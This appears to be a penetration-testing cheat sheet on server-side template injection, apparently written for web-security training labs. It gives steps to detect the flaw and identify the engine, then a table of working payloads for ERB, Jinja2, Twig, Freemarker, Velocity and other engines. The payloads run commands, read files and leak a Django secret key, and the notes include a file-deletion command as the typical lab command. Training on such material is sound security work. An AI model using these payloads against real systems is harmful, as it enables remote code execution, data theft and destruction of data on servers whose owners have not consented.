# Server-side template injection

User input concatenated into a template, then rendered server-side. Work it in Burp
Repeater: inject, read the raw response, branch. Three stages: detect → identify → exploit.

## Detect

Fuzz the parameter first; an error (ideally one that names a template engine) says the
input is reaching a template:

```
${{<%[%'"}}%\
```

Then pin the context:

- **plaintext** — input rendered as its own statement. Send math, look for the product:
  ```
  ${7*7}      {{7*7}}      <%= 7*7 %>
  ```
  `49` in the output = SSTI confirmed.
- **code** — input already sits inside an expression (e.g. `greeting=data.username`).
  Break out of the expression:
  ```
  data.username}}<tag>      # → Hello Carlos<tag>
  ```
  Output `Hello Carlos<tag>` confirms SSTI (not mere XSS): `data.username` was evaluated
  to its real value *and* `}}` closed the expression. Breakout char matches the engine:
  `}}` `%>` `"))` etc.

## Identify

Invalid syntax usually errors with the engine name (`<%= foobar %>` → Ruby ERB
`NameError`). When it renders silently, discriminate by which syntax evaluates:

```
a{{7*7}}b   → a49b  → {{ }} engine   then {{7*'7'}} → 49=Twig, 7777777=Jinja2
a${7*7}b    → a49b  → ${ } engine    (Freemarker / Mako / Smarty-ish)
a#set($x=7*7)${x}b → a49b → Velocity / other Java
{7*7}       → 49    → Smarty
{{7*7}} not evaluated (literal 7*7, no math) → Django (no arbitrary expr → see Explore)
```

## Exploit

Order of attack when the engine is known or guessed:

1. **Read** — inject the engine's own expression syntax to run a command / read a file
   (see table). Enough for most labs.
2. **Explore** — sandboxed / no obvious RCE: enumerate the objects in scope (a debug
   built-in, a `self` / environment object, Burp Intruder's variable-names wordlist) and
   pivot through a dangerous method or leaked secret.
3. **Docs** — engine known but syntax unfamiliar: read its official docs / FAQ for a
   built-in that executes code.
4. **Documented exploit** — language unknown, engine known: adapt a published RCE PoC.

### Engine payloads

| Engine | Lang | Confirm | RCE / read |
| --- | --- | --- | --- |
| ERB | Ruby | `<%= 7*7 %>` | `<%= system("cmd") %>` · `<%= File.open('/f').read %>` · `<%= Dir.entries('/') %>` |
| Tornado | Py | `{{7*7}}` | `{% import os %}{{os.system('cmd')}}` |
| Jinja2 | Py | `{{7*'7'}}`=7777777 | `{{cycler.__init__.__globals__.os.popen('cmd').read()}}` |
| Mako | Py | `${7*7}` | `<% import os %>${os.popen('cmd').read()}` |
| Django | Py | `{{7*7}}` not evaluated | no arbitrary RCE → `{% debug %}` · `{{settings.SECRET_KEY}}` |
| Twig | PHP | `{{7*'7'}}`=49 | `{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("cmd")}}` |
| Smarty | PHP | `{7*7}` | `{system('cmd')}` |
| Freemarker | Java | `${7*7}` | `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("cmd")}` |
| Velocity | Java | `#set($x=7*7)$x` | `$class.inspect("java.lang.Runtime").type.getRuntime().exec("cmd")` |
| Handlebars | Node | fuzz string errors | published PoC: `#with "s" as |string|` chain → `require("child_process").exec("cmd")` |

Paste the lab's real request into Repeater; URL-encode the payload when it rides in a GET
query parameter. `cmd` is usually `rm /home/carlos/morale.txt`.
